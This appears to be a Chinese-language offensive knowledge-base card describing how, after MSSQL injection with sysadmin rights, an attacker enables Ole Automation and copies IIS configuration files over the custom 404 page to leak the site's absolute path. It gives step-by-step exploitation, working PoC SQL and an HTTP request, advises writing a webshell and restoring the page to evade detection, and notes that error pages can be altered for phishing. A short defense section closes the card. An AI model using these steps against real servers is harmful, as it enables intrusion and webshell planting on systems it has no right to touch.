---
id: web-generic-sqli-mssql-iis-404-error-page-config-copy-physicalpath
title: MSSQL OLE 复制 IIS 配置覆盖自定义 404 错误页：请求不存在的页面让 IIS 回显 applicationHost.config/metabase.xml，泄露站点 physicalPath 绝对路径
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-ole-iis-404-error-page-config-copy-path-leak
tags:
- sqli
- mssql
- ole-automation
- sp-oacreate
- iis
- path-discovery
- file-copy
- webshell
- windows
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V964
  verified_at: '2026-11-18T08:33:04+08:00'
  notes: 已对照原文全文与12张图核对：图03 ASP.NET 报错回显 c:\inetpub\wwwroot\sql.aspx、图04 applicationHost.config 的 virtualDirectory physicalPath=%SystemDrive%\inetpub\wwwroot、图06 xp_dirtree 列 C:\、图07 view-source 请求不存在的 /aaa.htm 时 404 页回显配置内容（与卡内“复制配置覆盖404页后请求不存在页面”链路一致）、图12 新建数据库 aaaaa 均与原文叙述对应。原文明确 IIS7 配置 C:\Windows\System32\inetsrv\config\applicationHost.config → C:\inetpub\custerr\zh-CN\404.htm、IIS6 metabase.xml → C:\WINDOWS\Help\iisHelp\common\404b.htm，sp_oacreate copyfile 代码逐行一致；语言目录 zh-CN/zh-TW 说明一致；适用 2005 或高权限 2008 亦一致。dedup_review 成立：与 xp_dirtree 列目录、xp_cmdshell for /r 搜文件、FSO 写 webshell 三卡触发/PoC/目标不同；skip 的 OLE 写 shell 等段引用既有卡均存在，拒绝草稿已落 ingest/rejected/drafts 并确认存在。MSSQL/IIS 版本原文仅作环境演示未给受影响区间，affected_versions 为空正确。未验证点：未复现；服务账户写 custerr 目录需高权限，原文未给失败样例。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-iis-404-error-page-config-copy-physicalpath/
draft: false
kb_aliases:
- 404 页面读配置
- 自定义错误页泄露物理路径
- applicationHost.config physicalPath
- metabase.xml 读取
- sp_oacreate copyfile 404
- IIS 绝对路径泄露
---

## 一句话结论

MSSQL 注入拿到 sysadmin 且能开启 Ole Automation 时，如果 `xp_cmdshell`/`xp_dirtree` 都不可用，可用 `sp_oacreate 'scripting.filesystemobject'` 的 `copyfile` 把 IIS 配置文件覆盖到自定义错误页文件上——IIS7 把 `applicationHost.config` 复制成 `C:\inetpub\custerr\<语言>\404.htm`（IIS6 把 `metabase.xml` 复制成 `C:\WINDOWS\Help\iisHelp\common\404b.htm`）——随后访问任意不存在的页面触发 404，IIS 就会把配置文件内容当页面返回，其中的 `<virtualDirectory ... physicalPath="%SystemDrive%\inetpub\wwwroot" />` 直接给出站点绝对路径。

## 原理

- **自定义错误页由 IIS 静态提供**：IIS 为每个状态码配置错误页文件（IIS7 在 `C:\inetpub\custerr\<语言>\404.htm`，IIS6 在 `C:\WINDOWS\Help\iisHelp\common\404b.htm`）。请求不存在的资源时，IIS 返回该文件内容；若文件被替换为任意文本，IIS 会原样输出。
- **为什么能复制**：OLE Automation 的 `Scripting.FileSystemObject.copyfile(src,dst)` 以 SQL Server 服务账户身份执行文件复制；原文适用于 MSSQL 2005 或高权限启动的 2008（服务账户对 IIS 配置目录与错误页目录有读/写权限）。复制后配置文件内容即“寄生”在 404 页路径下。
- **配置里有什么**：IIS7 的 `applicationHost.config` 中 `<sites><site name="Default Web Site" id="1"><application path="/"><virtualDirectory path="/" physicalPath="%SystemDrive%\inetpub\wwwroot" />`，站点根目录一目了然；IIS6 的 `metabase.xml` 同样记录各站点根路径。拿到后即可精确写 WebShell/备份。
- **版本与语言差异**：错误页目录的语言子目录随系统语言变化（原文中文系统为 `zh-CN`，台湾繁体为 `zh-TW`，外语系统相应变化），复制前需确认目标路径；IIS6 与 IIS7 的配置文件与 404 页路径都不同。
- **为什么是“泄露”而非“文件读取”**：不需要 SQL 读取文件内容，也不依赖 `OPENROWSET`/`BULK INSERT`；只是把敏感文件搬到 Web 可访问的位置，再通过 HTTP 正常读取，绕开数据库侧文件读取限制。

## 触发条件

- MSSQL 注入点为 sysadmin/可执行 `sp_configure` 与 `sp_oacreate`，且支持堆叠语句。
- `Ole Automation Procedures` 可开启（默认关闭）；SQL Server 服务账户对 IIS 配置文件可读、对错误页目录可写（2005 或高权限 2008；低权服务账户可能失败）。
- 目标是 IIS 站点，且自定义错误页未被禁用/重定向；错误页文件路径已知或可推断（按系统语言）。
- 需要 Web 站点绝对路径以写 WebShell/备份；`xp_cmdshell`、`xp_dirtree` 等路径发现手段不可用或失败。

## 利用步骤

1. 确认权限与开关：
   `Select IS_SRVROLEMEMBER('sysadmin');`
   `EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'Ole Automation Procedures',1;RECONFIGURE;`
2. 确认目标 IIS 版本与错误页路径：IIS7 `C:\inetpub\custerr\zh-CN\404.htm`（语言按系统）；IIS6 `C:\WINDOWS\Help\iisHelp\common\404b.htm`。
3. 用 FSO 复制配置文件覆盖 404 页：
   ```sql
   declare @o int
   exec sp_oacreate 'scripting.filesystemobject', @o out
   exec sp_oamethod @o, 'copyfile',null,'C:\Windows\System32\inetsrv\config\applicationHost.config','C:\inetpub\custerr\zh-CN\404.htm';
   ```
   IIS6 则把源换成 `C:\Windows\system32\inetsrv\metabase.xml`，目标换成 `C:\WINDOWS\Help\iisHelp\common\404b.htm`。
4. 请求任意不存在的页面（如 `http://target/nonexistent.aspx`）触发 404，浏览器中应显示 XML 配置内容；搜索 `physicalPath` 得到站点根目录。
5. 用该路径写 WebShell（xp_cmdshell echo、sp_oacreate FileSystemObject CreateTextFile、日志备份等），并注意写完后尽量恢复 404 页（可选，避免影响业务/被发现）。
6. 若复制失败，检查服务账户权限、文件是否被占用、错误页路径/语言目录是否正确。

## PoC

开启 OLE：

```sql
exec sp_configure 'show advanced options', 1;RECONFIGURE;
exec sp_configure 'Ole Automation Procedures',1;RECONFIGURE;
```

复制配置覆盖 IIS7 404 页：

```sql
declare @o int
exec sp_oacreate 'scripting.filesystemobject', @o out
exec sp_oamethod @o, 'copyfile',null,'C:\Windows\System32\inetsrv\config\applicationHost.config','C:\inetpub\custerr\zh-CN\404.htm';
```

触发并读取：

```http
GET /definitely-not-exist.aspx HTTP/1.1
Host: target
```

回显中定位：

```xml
<virtualDirectory path="/" physicalPath="%SystemDrive%\inetpub\wwwroot" />
```

IIS6 变体：

```sql
exec sp_oamethod @o, 'copyfile',null,'C:\Windows\system32\inetsrv\metabase.xml','C:\WINDOWS\Help\iisHelp\common\404b.htm';
```

## 变体与关联

- **xp_dirtree 列目录**：不需要 Ole Automation，以数据库服务账户递归枚举目录找 web.config/站点根（库内已有专卡），与本卡的“复制配置到 Web 可读位置”是两条互补路径。
- **xp_cmdshell for /r 全盘搜索**：先上传唯一文件名再全盘定位（库内已有专卡），适合知道文件名不知道路径；本卡直接从配置读路径。
- **直接读配置文件**：有 xp_cmdshell/OPENROWSET 时可直接 `type`/读取 `applicationHost.config`，本卡是在文件读取受限时的 HTTP 侧泄露变体。
- **错误页写入的其他用途**：同样机制可把任意文件搬到 Web 目录读取，或篡改错误页做钓鱼/挂马；本卡只收录泄露物理路径这一用途。

## 检测与防御

- 保持 `Ole Automation Procedures` 默认关闭并策略锁定；审计 `sp_configure` 与 `sp_oacreate`/`sp_oamethod` 调用。
- 限制 SQL Server 服务账户对 `C:\inetpub\custerr`、`C:\WINDOWS\Help\iisHelp` 与 IIS 配置目录的读写权限；站库分离，数据库账户不得访问 Web 目录。
- 对自定义错误页目录做文件完整性监控（404.htm 被修改/大小变化告警）；定期比对 `applicationHost.config` 是否被复制外泄。
- IIS 可关闭详细自定义错误或把错误页指向不可写路径；WAF 拦截堆叠语句与 `sp_oacreate` 关键字。

## 备注

- 原文环境为 Windows 2008 + MSSQL 2008 + IIS7 与 Windows 2003 + MSSQL 2005 + IIS6；原文指出该方法适用于 2005 或高权限启动的 2008。
- 原文截图展示的是通过 Web 读取被复制出来的配置内容（view-source 页面显示 applicationHost.config 的 `<virtualDirectory physicalPath=...>`），与“覆盖 404 页后触发 404 读取”的原理一致；不同系统语言需替换 `zh-CN` 目录。
- 依赖服务账户对错误页目录可写，低权环境可能失败，confidence 记 medium；本卡只覆盖路径泄露，写 WebShell 链见库内相关卡。
